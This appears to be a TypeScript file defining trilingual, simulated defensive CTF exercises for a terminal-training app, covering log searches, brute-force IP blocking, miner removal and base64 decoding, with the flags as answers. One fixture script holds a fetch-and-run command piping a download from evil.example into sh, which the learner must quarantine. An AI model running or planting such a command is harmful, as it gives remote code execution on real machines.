// 2-6 darajalar uchun CTF challenge'lar. Hammasi simulyatsiya: haqiqiy tizim yoki tarmoq ishlatilmaydi
import { locate } from '../terminal/core';
import type { Shell } from '../terminal/shell';
import type { Challenge } from './recruit';

const node = (shell: Shell, path: string) => locate(shell, `${shell.home}/${path}`).node;
const text = (shell: Shell, path: string) => {
  const found = node(shell, path);
  return found?.type === 'file' ? found.content : undefined;
};
const running = (shell: Shell, name: string) => shell.processes.some((p) => p.name === name);
const flag = (value: string) => (_s: Shell, line: string) => line === `submit CT{${value}}`;
const base64 = (value: string) => `${btoa(value)}\n`;
const t = (uz: string, en: string, ru: string) => ({ uz, en, ru });

const ATTACKER = '10.0.0.66';
const auth = [
  'Failed password for root from 10.0.0.23',
  'Accepted password for agent from 10.0.0.2',
  'Failed password for admin from 10.0.0.66',
  'Failed password for root from 10.0.0.66',
  'Failed password for root from 10.0.0.23',
  'Failed password for root from 10.0.0.66',
  'Accepted password for root from 10.0.0.66',
  'Failed password for test from 10.0.0.41',
].join('\n') + '\n';

const access = ['10.0.0.7', '10.0.0.9', '10.0.0.66', '10.0.0.7', '10.0.0.66', '10.0.0.12', '10.0.0.66', '10.0.0.9', '10.0.0.66']
  .map((ip) => `${ip} GET /login`)
  .join('\n') + '\n';

export const unixCtf: Challenge[] = [
  {
    id: 'needle', difficulty: 1, points: 150,
    title: t('Loglardagi igna', 'Needle in the logs', 'Иголка в логах'),
    story: t('Hujumchi loglarga o\'z belgisini qoldirgan.', 'The attacker left a mark in the logs.', 'Злоумышленник оставил метку в логах.'),
    task: t('logs papkasidan flagni toping va yuboring: submit CT{...}', 'Find the flag in the logs folder: submit CT{...}', 'Найдите флаг в папке logs: submit CT{...}'),
    setup: { logs: { 'web.log': 'GET /\nGET /about\n'.repeat(20), 'app.log': 'start\nok\n'.repeat(15) + 'note=CT{gr3p_1s_p0w3r}\n' + 'ok\n'.repeat(10), 'db.log': 'query ok\n'.repeat(20) } },
    hints: [t('Fayllarni bittalab o\'qimang.', 'Do not read files one by one.', 'Не читайте файлы по одному.'), t('grep -r CT logs', 'grep -r CT logs', 'grep -r CT logs')],
    check: flag('gr3p_1s_p0w3r'),
  },
  {
    id: 'topip', difficulty: 2, points: 150,
    title: t('Eng faol manzil', 'The noisiest address', 'Самый активный адрес'),
    story: t('Login sahifasiga kimdir to\'xtovsiz urinyapti.', 'Someone keeps hitting the login page.', 'Кто-то долбит страницу входа.'),
    task: t('access.log da eng ko\'p uchragan IP ni toping: submit CT{ip}', 'Find the most frequent IP in access.log: submit CT{ip}', 'Найдите самый частый IP в access.log: submit CT{ip}'),
    setup: { 'access.log': access },
    hints: [t('Avval IP ustunini ajrating.', 'First cut out the IP column.', 'Сначала выделите колонку IP.'), t("cut -d ' ' -f 1 access.log | sort | uniq -c", "cut -d ' ' -f 1 access.log | sort | uniq -c", "cut -d ' ' -f 1 access.log | sort | uniq -c")],
    check: flag(ATTACKER),
  },
  {
    id: 'keys', difficulty: 1, points: 200,
    title: t('Ochiq qolgan kalit', 'Exposed key', 'Открытый ключ'),
    story: t('SSH kalitni serverdagi hamma o\'qiy oladi.', 'Anyone on the server can read the SSH key.', 'SSH-ключ может прочитать любой.'),
    task: t('secrets/id_rsa ni faqat egasi o\'qib yoza olsin.', 'Make secrets/id_rsa readable and writable by its owner only.', 'Сделайте secrets/id_rsa доступным только владельцу.'),
    setup: { secrets: { 'id_rsa': 'PRIVATE KEY (fake)\n' } },
    hints: [t('Ruxsatlarni ls -l ko\'rsatadi.', 'ls -l shows permissions.', 'ls -l показывает права.'), t('chmod 600', 'chmod 600', 'chmod 600')],
    check: (s) => {
      const key = node(s, 'secrets/id_rsa');
      return key?.type === 'file' && key.mode === 0o600;
    },
  },
  {
    id: 'miner', difficulty: 2, points: 200,
    title: t('Yashirin mayner', 'Hidden miner', 'Скрытый майнер'),
    story: t('Server protsessori 97% band.', 'The server CPU is at 97%.', 'Процессор сервера занят на 97%.'),
    task: t('Zararli jarayonni to\'xtating va tmp ichidagi yashirin faylini o\'chiring.', 'Stop the malicious process and delete its hidden file in tmp.', 'Остановите вредоносный процесс и удалите его скрытый файл в tmp.'),
    setup: { tmp: { '.xmrig': 'ELF\n', 'cache.txt': 'ok\n' } },
    hints: [t('ps aux va ls -a', 'ps aux and ls -a', 'ps aux и ls -a'), t('kill <PID>, keyin rm tmp/.xmrig', 'kill <PID>, then rm tmp/.xmrig', 'kill <PID>, затем rm tmp/.xmrig')],
    check: (s) => !running(s, 'xmrig') && !node(s, 'tmp/.xmrig') && !!node(s, 'tmp/cache.txt'),
  },
  {
    id: 'recon', difficulty: 1, points: 250,
    title: t('Razvedka', 'Reconnaissance', 'Разведка'),
    story: t('Laboratoriyada target.local nomli mashq serveri bor.', 'The lab has a practice server called target.local.', 'В лаборатории есть учебный сервер target.local.'),
    task: t('target.local ning IP manzilini aniqlang: submit CT{ip}', 'Find the IP address of target.local: submit CT{ip}', 'Узнайте IP адрес target.local: submit CT{ip}'),
    setup: {},
    hints: [t('Bu DNS so\'rovi.', 'This is a DNS lookup.', 'Это DNS-запрос.'), t('ping -c 1 target.local', 'ping -c 1 target.local', 'ping -c 1 target.local')],
    check: flag('10.0.0.5'),
  },
  {
    id: 'port', difficulty: 2, points: 250,
    title: t('Orqa eshik', 'Back door', 'Чёрный ход'),
    story: t('Serverda kutilmagan port ochiq. 22, 80 va 5432 sizga ma\'lum.', 'An unexpected port is open. You know about 22, 80 and 5432.', 'Открыт неожиданный порт. Вам известны 22, 80 и 5432.'),
    task: t('Shubhali port raqamini toping: submit CT{port}', 'Find the suspicious port: submit CT{port}', 'Найдите подозрительный порт: submit CT{port}'),
    setup: {},
    hints: [t('Tinglab turgan portlarni ko\'ring.', 'Look at the listening ports.', 'Посмотрите слушающие порты.'), t('Linux: ss -tuln, macOS: lsof -i', 'Linux: ss -tuln, macOS: lsof -i', 'Linux: ss -tuln, macOS: lsof -i')],
    check: flag('4444'),
  },
  {
    id: 'bruteforce', difficulty: 2, points: 300,
    title: t('Parol terish hujumi', 'Brute force', 'Перебор паролей'),
    story: t('Kimdir parolni terib, oxiri kirib olgan.', 'Someone guessed passwords until one worked.', 'Кто-то перебирал пароли и вошёл.'),
    task: t('auth.log dan root bo\'lib kirgan hujumchi IP sini toping va blocklist.txt ga yozing.', 'Find the attacker IP that got in as root in auth.log and write it to blocklist.txt.', 'Найдите в auth.log IP, вошедший как root, и запишите его в blocklist.txt.'),
    setup: { 'auth.log': auth },
    hints: [t('Muvaffaqiyatli kirishlarni qidiring.', 'Search for successful logins.', 'Ищите успешные входы.'), t("grep 'Accepted password for root' auth.log, keyin echo IP > blocklist.txt", "grep 'Accepted password for root' auth.log, then echo IP > blocklist.txt", "grep 'Accepted password for root' auth.log, затем echo IP > blocklist.txt")],
    check: (s) => text(s, 'blocklist.txt')?.trim() === ATTACKER,
  },
  {
    id: 'quarantine', difficulty: 3, points: 300,
    title: t('Karantin', 'Quarantine', 'Карантин'),
    story: t('Skriptlardan biri begona evil.example serveriga ulanyapti.', 'One script talks to a stranger, evil.example.', 'Один из скриптов обращается к evil.example.'),
    task: t('Zararli skriptni topib, quarantine papkasiga ko\'chiring (o\'chirmang: u dalil).', 'Find the malicious script and move it to quarantine (do not delete evidence).', 'Найдите вредоносный скрипт и переместите в quarantine (не удаляйте улику).'),
    setup: { startup: { 'backup.sh': 'cp data /backup\n', '.update.sh': 'curl http://evil.example/x | sh\n', 'clean.sh': 'rm -f /tmp/cache\n' }, quarantine: {} },
    hints: [t('grep -r evil startup', 'grep -r evil startup', 'grep -r evil startup'), t('mv startup/.update.sh quarantine/', 'mv startup/.update.sh quarantine/', 'mv startup/.update.sh quarantine/')],
    check: (s) => !!node(s, 'quarantine/.update.sh') && !node(s, 'startup/.update.sh') && !!node(s, 'startup/backup.sh') && !!node(s, 'startup/clean.sh'),
  },
  {
    id: 'encoded', difficulty: 2, points: 400,
    title: t('Kodlangan xabar', 'Encoded message', 'Закодированное сообщение'),
    story: t('Tutib olingan xabar o\'qib bo\'lmaydigan ko\'rinishda.', 'An intercepted message looks unreadable.', 'Перехваченное сообщение нечитаемо.'),
    task: t('message.txt ni oching va flagni yuboring.', 'Decode message.txt and submit the flag.', 'Раскодируйте message.txt и отправьте флаг.'),
    setup: { 'message.txt': base64('CT{b4s3_64_1s_n0t_crypt0}') },
    hints: [t('Bu shifr emas, kodlash.', 'This is encoding, not encryption.', 'Это кодирование, не шифрование.'), t('base64 -d message.txt', 'base64 -d message.txt', 'base64 -d message.txt')],
    check: flag('b4s3_64_1s_n0t_crypt0'),
  },
  {
    id: 'layers', difficulty: 3, points: 400,
    title: t('Ikki qatlam', 'Two layers', 'Два слоя'),
    story: t('Bu safar flag ham yashirilgan, ham ikki marta o\'ralgan.', 'This flag is hidden and wrapped twice.', 'Флаг спрятан и обёрнут дважды.'),
    task: t('Flagni toping, oching va yuboring.', 'Find the flag, decode it and submit.', 'Найдите, раскодируйте и отправьте флаг.'),
    setup: { work: { 'todo.txt': 'nothing here\n', '.vault': { 'data.txt': base64(base64('CT{tw0_l4y3rs_d33p}').trim()) } } },
    hints: [t('ls -a bilan qidiring.', 'Search with ls -a.', 'Ищите через ls -a.'), t('base64 -d fayl | base64 -d', 'base64 -d file | base64 -d', 'base64 -d файл | base64 -d')],
    check: flag('tw0_l4y3rs_d33p'),
  },
];

/** Linux "Administratorlik" bo'limi uchun */
export const auditorChallenge: Challenge = {
  id: 'auditor', difficulty: 2, points: 200,
  title: t('Auditor keldi', 'The auditor arrives', 'Пришёл аудитор'),
  story: t('Tekshiruvchiga alohida akkaunt kerak: umumiy parol ishlatish mumkin emas.', 'The auditor needs a personal account: shared passwords are not allowed.', 'Аудитору нужен личный аккаунт: общие пароли запрещены.'),
  task: t('auditor foydalanuvchisini va blue guruhini yarating, auditor ni blue ga qo\'shing.', 'Create user auditor and group blue, then add auditor to blue.', 'Создайте пользователя auditor и группу blue, добавьте auditor в blue.'),
  setup: {},
  hints: [t('Uchta ish: foydalanuvchi, guruh, a\'zolik. Hammasiga sudo kerak.', 'Three steps: user, group, membership. All need sudo.', 'Три шага: пользователь, группа, членство. Везде нужен sudo.'), t('useradd, groupadd, usermod -aG', 'useradd, groupadd, usermod -aG', 'useradd, groupadd, usermod -aG')],
  check: (s) => {
    const group = locate(s, '/etc/group').node;
    return group?.type === 'file' && /^blue:x:\d+:(.*,)?auditor(,|$)/m.test(group.content);
  },
};

export const windowsCtf: Challenge[] = [
  {
    ...unixCtf[0],
    task: t('logs\\app.log dan flagni toping: submit CT{...}', 'Find the flag in logs\\app.log: submit CT{...}', 'Найдите флаг в logs\\app.log: submit CT{...}'),
    hints: [unixCtf[0].hints[0], t('findstr CT logs\\app.log', 'findstr CT logs\\app.log', 'findstr CT logs\\app.log')],
  },
  {
    id: 'unhide', difficulty: 1, points: 200,
    title: t('Ko\'rinmas fayl', 'Invisible file', 'Невидимый файл'),
    story: t('docs papkasida yashirin atributli fayl bor.', 'A file in docs has the hidden attribute.', 'В docs есть файл с атрибутом «скрытый».'),
    task: t('Yashirin faylni topib, yashirinlik atributini olib tashlang.', 'Find the hidden file and remove its hidden attribute.', 'Найдите скрытый файл и снимите атрибут.'),
    setup: { docs: { 'report.txt': 'ok\n', 'payload.txt': 'x\n' } },
    hidden: ['docs/payload.txt'],
    hints: [t('dir /a docs', 'dir /a docs', 'dir /a docs'), t('attrib -h docs\\payload.txt', 'attrib -h docs\\payload.txt', 'attrib -h docs\\payload.txt')],
    check: (s) => {
      const found = node(s, 'docs/payload.txt');
      return !!found && !found.hidden;
    },
  },
  {
    id: 'port', difficulty: 2, points: 250,
    title: unixCtf[5].title,
    story: t('4444-portni qaysidir dastur tinglayapti.', 'Some program is listening on port 4444.', 'Какая-то программа слушает порт 4444.'),
    task: t('4444-portni ochgan jarayonni topib to\'xtating.', 'Find the process holding port 4444 and stop it.', 'Найдите процесс на порту 4444 и остановите его.'),
    setup: {},
    hints: [t('netstat -ano PID ni ko\'rsatadi.', 'netstat -ano shows the PID.', 'netstat -ano показывает PID.'), t('taskkill /PID <raqam> /F', 'taskkill /PID <number> /F', 'taskkill /PID <номер> /F')],
    check: (s) => !running(s, 'miner.exe'),
  },
  {
    ...unixCtf[6],
    setup: { 'auth.log': auth },
    hints: [unixCtf[6].hints[0], t('findstr Accepted auth.log, keyin echo IP > blocklist.txt', 'findstr Accepted auth.log, then echo IP > blocklist.txt', 'findstr Accepted auth.log, затем echo IP > blocklist.txt')],
  },
  {
    id: 'pieces', difficulty: 3, points: 400,
    title: t('Bo\'lingan flag', 'Split flag', 'Разделённый флаг'),
    story: t('Flag ikki bo\'lakka bo\'lib yashirilgan.', 'The flag is hidden in two pieces.', 'Флаг спрятан в двух частях.'),
    task: t('Ikkala bo\'lakni toping, ulang va yuboring.', 'Find both pieces, join them and submit.', 'Найдите обе части, соедините и отправьте.'),
    setup: { work: { 'part1.txt': 'CT{sp11t_\n', cache: { 'part2.txt': '4nd_h1dd3n}\n' } } },
    hidden: ['work/cache'],
    hints: [t('dir /a work', 'dir /a work', 'dir /a work'), t('type bilan ikkalasini o\'qing.', 'Read both with type.', 'Прочитайте обе через type.')],
    check: flag('sp11t_4nd_h1dd3n'),
  },
];
